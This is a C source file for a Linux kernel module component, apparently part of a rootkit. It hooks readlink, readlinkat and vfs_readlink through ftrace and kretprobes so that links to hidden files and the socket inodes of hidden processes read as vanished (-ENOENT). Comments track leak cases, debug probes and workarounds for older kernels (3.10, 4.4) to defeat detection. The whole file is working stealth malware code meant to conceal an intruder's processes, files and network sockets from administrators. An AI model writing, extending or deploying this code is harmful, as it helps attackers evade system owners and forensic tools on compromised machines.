#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/audit.h"

/* v8.12 (SCM-1): a hidden socket's inode leaks through /proc/<pid>/fd
 * symlinks of NON-hidden processes that received the fd (SCM_RIGHTS or
 * fork): readlink prints "socket:[ino]" while the matching /proc/net
 * row is suppressed by audit.c's inode filter — the inode itself is a
 * stable identifier that proves the hidden socket exists. Filter those
 * symlinks the same way: "socket:[<digits>]" whose inode is in
 * hidden_socket_inodes reads as a vanished link (-ENOENT). */
static notrace bool is_hidden_socket_link(const char *buf)
{
    unsigned long ino = 0;
    const char *p;

    if (strncmp(buf, "socket:[", 8) != 0)
        return false;
    p = buf + 8;
    if (*p < '0' || *p > '9')
        return false;
    while (*p >= '0' && *p <= '9') {
        ino = ino * 10 + (*p - '0');
        p++;
    }
    if (*p != ']' || p[1] != '\0')
        return false;
    if (is_inode_hidden(ino))
        return true;
    /* Stale-table guard: a socket opened by a process AFTER it hid
     * itself is not in the inode snapshot yet. Re-scan once on the
     * socket:[..] miss (readlink of a socket fd is rare) so an
     * SCM_RIGHTS-passed fd cannot leak through a fresh inode. */
    nch_scan_hidden_process_sockets();
    /* One-shot miss probe: C28 leaks on 3.10/4.4 even with the
     * sys_readlinkat kretprobe alive. Print the inode, the post-rescan
     * verdict and the table size so the next run separates 'rescan
     * found nothing' from 'rescan found it but the table lookup still
     * misses'. */
    {
        static bool nch_sl_miss_printed;
        if (!READ_ONCE(nch_sl_miss_printed)) {
            WRITE_ONCE(nch_sl_miss_printed, true);
            pr_err("nch: socklink miss (ino %lu hit %d count %d)\n",
                   ino, is_inode_hidden(ino),
                   hidden_socket_inode_count());
        }
    }
    return is_inode_hidden(ino);
}

static asmlinkage long (*orig_readlink)(const struct pt_regs *);
static asmlinkage long (*orig_readlink32)(const struct pt_regs *);

static notrace asmlinkage long hook_readlink(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink(regs);
}

static notrace asmlinkage long hook_readlink32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink32(regs);
}

/* v8.10: readlink(2) resolves the link TARGET after the syscall-path hook
 * runs, so /proc/<pid>/fd/N, cwd, root and exe — none of which carry a
 * hidden name — still printed the hidden path they resolve to. Hook
 * vfs_readlink (the shared resolver for every readlinkat caller) and
 * post-filter the filled user buffer: if the resolved target is hidden,
 * report -ENOENT, the same answer the kernel gives for a vanished
 * /proc/<pid>/fd link. */
static int (*orig_vfs_readlink)(struct dentry *, char __user *, int);

static notrace long hooked_vfs_readlink(struct dentry *dentry,
                                        char __user *buffer, int bufsiz)
{
    char *buf;
    long copied;
    long ret;

    ret = orig_vfs_readlink(dentry, buffer, bufsiz);
    if (ret <= 0)
        return ret;

    buf = __getname();
    if (!buf)
        return ret; /* fail-open: buffer already filled */

    copied = strncpy_from_user(buf, buffer, PATH_MAX - 1);
    if (copied >= 0) {
        buf[PATH_MAX - 1] = '\0';
        if (should_hide_path_kern(buf) || is_hidden_socket_link(buf)) {
            __putname(buf);
            return -ENOENT;
        }
    }
    __putname(buf);
    return ret;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_readlink", hook_readlink, &orig_readlink),
    HOOK("__ia32_sys_readlink", hook_readlink32, &orig_readlink32),
    HOOK("vfs_readlink", hooked_vfs_readlink, &orig_vfs_readlink),
};
#else
/* P6 phase 6: vfs_readlink on the kprobe backend (<4.17). The ftrace
 * tier POST-filters the link target the resolver already wrote into
 * the user buffer, so this hook is a KRETprobe pair:
 *  - entry (C-ABI: dentry=di, buffer=si, bufsiz=dx): save buffer+size;
 *  - ret (kretprobe trampoline regs: only the RETURN VALUE is
 *    meaningful): if the resolver filled >0 bytes, copy the user
 *    buffer into a per-CPU scratch (pagefault_disable — a faulting
 *    page yields -EFAULT, no sleeping allocator in INT3/trampoline
 *    context) and run should_hide_path_kern on it; a hidden target
 *    rewrites the return to -ENOENT, the same answer the kernel gives
 *    for a vanished /proc/<pid>/fd link. Copy failure → fail-open
 *    (leave the real answer). The sys_readlink path hook is the same
 *    syscall-entry pre_handler shape as hiding_stat and needs no
 *    kretprobe: the kprobe tier already covers readlink via
 *    getname_flags on <4.17, so only vfs_readlink is added here. */
struct nch_readlink_ctx {
    char __user *buffer;
    int bufsiz;
};

#define NCH_RL_BUF 512   /* same prefix+basename bound as hiding_stat */

static DEFINE_PER_CPU(char[NCH_RL_BUF], nch_rl_pcpu_buf);

static int nch_rl_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
    struct nch_readlink_ctx *d = (struct nch_readlink_ctx *)ri->data;

    d->buffer = (char __user *)regs->si;
    d->bufsiz = (int)regs->dx;
    return 0;
}

static int nch_rl_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
    struct nch_readlink_ctx *d = (struct nch_readlink_ctx *)ri->data;
    long ret = (long)regs->ax;
    char *buf;
    long copied;
    /* One-shot liveness probe: C13e/C28 still leak on 4.4 with the
     * kretprobe registered and nothing skipped. Print once on the first
     * successful readlink return: 'readlink kretprobe alive' proves the
     * probe fires and the filter logic missed; silence means the probe
     * never fires despite registering. */
    static bool nch_rl_alive_printed;
    if (!READ_ONCE(nch_rl_alive_printed)) {
        WRITE_ONCE(nch_rl_alive_printed, true);
        pr_err("nch: readlink kretprobe alive (ret %ld buf %px siz %d)\n",
               ret, d->buffer, d->bufsiz);
    }

    if (ret <= 0 || !d->buffer || d->bufsiz <= 0)
        return 0;

    buf = this_cpu_ptr(nch_rl_pcpu_buf);
    pagefault_disable();
    copied = strncpy_from_user(buf, d->buffer,
                               min_t(long, d->bufsiz, NCH_RL_BUF - 1));
    pagefault_enable();
    if (copied <= 0)
        return 0;               /* fault: fail-open */
    buf[copied] = '\0';
    /* Sample probe: print the first 5 successful readlink targets so a
     * run where C13e/C28 still leak shows whether the fd/socket links
     * ever reach this handler (4.4: they did not via sys_readlinkat
     * alone — matrix 50562095176). */
    {
        static atomic_t nch_rl_samples = ATOMIC_INIT(0);
        int samples = atomic_inc_return(&nch_rl_samples);

        if (samples <= 5)
            pr_err("nch: readlink sample %d (%s)\n", samples, buf);
    }
    /* Hide-hit probe (replaces the one-shot sample): C13e leaks on 4.4
     * with the kretprobe alive and the filter verdict on a normal path
     * already proven (sample "…/devices/virtual/dmi/id hide 0"). Print
     * EVERY should_hide_path_kern hit (max 3) — if C13e still leaks
     * while these lines appear, the regs->ax write in the 4.4 kretprobe
     * trampoline is not reaching the caller and the suppression needs a
     * different mechanism. */
    if (should_hide_path_kern(buf)) {
        static atomic_t nch_rl_hits = ATOMIC_INIT(0);
        int hits = atomic_inc_return(&nch_rl_hits);

        if (hits <= 3)
            pr_err("nch: readlink hide hit %d (%s) -> ax -ENOENT\n",
                   hits, buf);
    }
    if (should_hide_path_kern(buf) || is_hidden_socket_link(buf))
        /* regs_set_return_value() absent on 3.10/4.4 — write x86_64's
         * return register directly (kretprobe handlers are x86_64-only
         * in this tree, same as sd_kallsyms_ret_handler). */
        regs->ax = (unsigned long)(-ENOENT);
    return 0;
}

/* 3.10/4.4 call inode->i_op->readlink straight from sys_readlinkat —
 * vfs_readlink is never on that path (it serves nfs/overlay only), so the
 * vfs_readlink kretprobe never fires for /proc/<pid>/fd links there and
 * both the hidden-path target (C13e) and the socket:[ino] target (C28)
 * leak. Hook sys_readlinkat itself: entry saves the user buffer
 * (arg3=buf in dx, arg4=bufsiz in cx — different ABI from vfs_readlink),
 * ret reuses nch_rl_ret. */
static int nch_rl_sys_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
    struct nch_readlink_ctx *d = (struct nch_readlink_ctx *)ri->data;

    d->buffer = (char __user *)regs->dx;
    d->bufsiz = (int)regs->cx;
    return 0;
}

/* readlink(2) (no "at") entry: (path=di, buf=si, bufsiz=dx) — a
 * different ABI from readlinkat's (dfd=di, path=si, buf=dx, bufsiz=cx).
 * Ubuntu 4.4 inlines sys_readlinkat into sys_readlink (matrix
 * 50562095176: the sys_readlinkat kretprobe fired for a /sys readlink
 * sample but never for /proc/<pid>/fd links, no hide-hit and no
 * socklink-miss probe lines), so the fd-target filter needs a probe on
 * sys_readlink itself. On kernels where sys_readlink still calls
 * sys_readlinkat both probes fire for one readlink: the inner
 * suppression is overwritten by the outer's identical verdict, so the
 * double hit is a harmless no-op. */
static int nch_rl_sys_entry_readlink(struct kretprobe_instance *ri,
                                     struct pt_regs *regs)
{
    struct nch_readlink_ctx *d = (struct nch_readlink_ctx *)ri->data;

    d->buffer = (char __user *)regs->si;
    d->bufsiz = (int)regs->dx;
    return 0;
}

static struct ftrace_hook hooks[] = {
    KHOOK_KRET("sys_readlinkat", nch_rl_sys_entry, nch_rl_ret,
               sizeof(struct nch_readlink_ctx)),
    KHOOK_KRET("sys_readlink", nch_rl_sys_entry_readlink, nch_rl_ret,
               sizeof(struct nch_readlink_ctx)),
};
#endif

notrace int hiding_readlink_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_readlink_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
